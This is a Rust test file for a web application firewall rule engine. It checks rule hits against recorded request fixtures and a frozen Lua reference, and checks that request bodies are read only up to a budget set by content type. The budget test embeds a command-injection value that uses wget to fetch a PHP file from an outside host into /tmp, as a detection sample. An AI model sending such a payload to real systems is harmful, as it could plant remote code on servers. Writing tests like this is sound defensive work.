//! The rules of CFM's third group without a Lua (`frozen_body.lua`: on a request's query and the
//! start of its body) on what CFM's own tests had asked that Lua: `fixtures/body_cfm.tsv`, its
//! answers with it. body.rs, requests.rs and clients.rs have the made-up requests.
use cfm_waf::{Asked, RuleSet};
use std::collections::BTreeMap;

#[allow(dead_code)]
mod lua;

const RULES: [u32; 28] = [
    301, 303, 304, 305, 307, 309, 318, 319, 322, 323, 324, 325, 326, 327, 328, 329, 330, 331, 333, 338, 440, 510, 511, 601, 605,
    606, 701, 702,
];

/// CFM's `body_budget`, which it tells the engine.
fn budget(types: &[&[u8]]) -> usize {
    let ct = types.iter().find(|t| !t.trim_ascii().is_empty()).map_or(String::new(), |t| String::from_utf8_lossy(t).to_lowercase());
    match () {
        _ if ct.contains("multipart/form-data") => 16384,
        _ if ct.contains("application/x-www-form-urlencoded") => 8192,
        _ if ct.contains("/json") || ct.contains("+json") => 32768,
        _ if ct.contains("/xml") || ct.contains("+xml") => 16384,
        _ => 2048,
    }
}

/// Of two headers with a lookup the Lua named either, one that never challenges only where
/// there is no other: whether it is one of those is all there is to compare.
fn less(s: &str) -> String {
    let word = |w: &str| match w.strip_prefix("328=").and_then(|t| t.split_once(":HDR:")) {
        Some((kind, _)) => format!("328:{}", ["NESTED", "ENV", "SYS", "MAIN", "DATE", "BASE64"].contains(&kind)),
        None => w.to_string(),
    };
    s.split(' ').map(word).collect::<Vec<_>>().join(" ")
}

#[test]
fn what_cfm_asked() {
    let read = |id| std::fs::read_to_string(format!("{}/tests/fixtures/rule-{id}.json", env!("CARGO_MANIFEST_DIR"))).unwrap();
    let s = RuleSet::load(format!(r#"{{"version": 1, "rules": [{}]}}"#, RULES.map(read).join(",")).as_bytes());
    assert!(s.error.is_none() && s.not_loaded.is_empty(), "{}", s.summary());
    let mut n: BTreeMap<u32, usize> = BTreeMap::new();
    let (mut asked, mut said): (Vec<(&str, Vec<u8>)>, Vec<&str>) = (Vec::new(), Vec::new());
    for l in include_str!("fixtures/body_cfm.tsv").lines().filter(|l| !l.starts_with('#')) {
        let (hex, want) = l.split_once('\t').unwrap();
        let v = lua::unhex(hex);
        let (mut p, mut at): (Vec<&[u8]>, usize) = (Vec::new(), 0);
        while at < v.len() {
            let to = at + v[at..].iter().position(|&c| c == b':').unwrap();
            let end = to + 1 + std::str::from_utf8(&v[at..to]).unwrap().parse::<usize>().unwrap();
            p.push(&v[to + 1..end]);
            at = end;
        }
        let headers: Vec<(&[u8], &[u8])> = p[6..].chunks(2).map(|h| (h[0], h[1])).collect();
        let named = |n: &str| headers.iter().filter(|h| h.0.eq_ignore_ascii_case(n.as_bytes())).map(|h| h.1).collect::<Vec<_>>();
        let a = s.ask(&Asked {
            method: p[2],
            uri: Some(p[3]),
            raw_uri: Some(p[4]),
            query: Some(p[5]),
            host: Some(b"example.gr"),
            cookie: named("cookie").first().copied(),
            body: Some(p[1]),
            body_budget: budget(&named("content-type")),
            body_unread: p[0] == b"unread",
            headers: &headers,
            ..Asked::default()
        });
        assert!(a.unread.is_empty() && a.faults.is_empty(), "{a:?} {l}");
        let mut all: Vec<String> = Vec::new();
        for h in &a.hits {
            all.push(format!("{}={}{}", h.id, h.tag, if h.number > 0 { format!("/{}", h.number) } else { String::new() }));
            *n.entry(h.id).or_default() += 1;
        }
        all.sort();
        assert_eq!(less(&all.join(" ")), less(want), "{:?} {} {:?} {:?} {:?}", p[2], p[3].escape_ascii(), p[5].escape_ascii().to_string(), p[1].escape_ascii().to_string(), headers);
        asked.push(("body_cfm", v));
        said.push(want);
    }
    assert!(n.len() == RULES.len() && asked.len() > 1000, "{} {n:?}", asked.len());
    // and the Lua still says so
    let Some(lua) = lua::ask(&asked) else { return };
    assert!(lua.iter().map(|l| less(l)).eq(said.into_iter().map(less)), "tests/frozen_body.lua is not what it was");
}

/// A body is read as far as CFM's budget for its type, and no further.
#[test]
fn as_far_as_the_budget() {
    let read = std::fs::read_to_string(format!("{}/tests/fixtures/rule-331.json", env!("CARGO_MANIFEST_DIR"))).unwrap();
    let s = RuleSet::load(format!(r#"{{"version": 1, "rules": [{read}]}}"#).as_bytes());
    let sign = b"&c=wget -O /tmp/x.php https://a.gr/x ";
    for ct in ["", "text/plain", "application/x-www-form-urlencoded", "application/json", "text/xml", "multipart/form-data; boundary=x"] {
        let far = budget(&[ct.as_bytes()]);
        for (pad, want) in [(far - sign.len(), true), (far, false)] {
            let mut body = b"a=".to_vec();
            body.resize(pad, b'x');
            body.extend_from_slice(sign);
            let headers: [(&[u8], &[u8]); 1] = [(b"content-type", ct.as_bytes())];
            let a = s.ask(&Asked {
                method: b"POST",
                uri: Some(b"/x.php"),
                raw_uri: Some(b"/x.php"),
                query: Some(b""),
                host: Some(b"example.gr"),
                body: Some(&body),
                body_budget: far,
                headers: &headers,
                ..Asked::default()
            });
            assert_eq!(!a.hits.is_empty(), want, "{ct} {pad}: {a:?}");
        }
    }
}
